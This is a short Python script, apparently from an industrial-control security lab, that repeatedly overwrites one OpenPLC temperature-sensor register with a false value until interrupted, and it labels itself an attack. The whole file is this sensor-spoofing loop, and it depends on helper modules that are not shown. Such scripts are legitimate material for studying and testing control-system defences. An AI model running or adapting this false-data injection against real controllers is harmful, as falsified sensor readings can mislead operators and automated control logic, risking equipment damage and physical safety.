"""Continuously overwrite one OpenPLC temperature-sensor register."""

import time

import config
from plc_module import PLCModule


def main():
    plc = PLCModule()
    sensor_id = config.COMPROMISED_SENSOR_ID
    false_temperature = config.FALSE_TEMPERATURE
    temperature_x10 = round(false_temperature * 10)

    try:
        plc.connect()
        print(
            f"Writing {false_temperature:.1f} C to sensor {sensor_id}. "
            "Press Ctrl+C to stop."
        )
        while True:
            plc.write_sensor_temperature(sensor_id, temperature_x10)
            time.sleep(0.2)
    except KeyboardInterrupt:
        print("\nAttack stopped.")
    finally:
        plc.close()


if __name__ == "__main__":
    main()
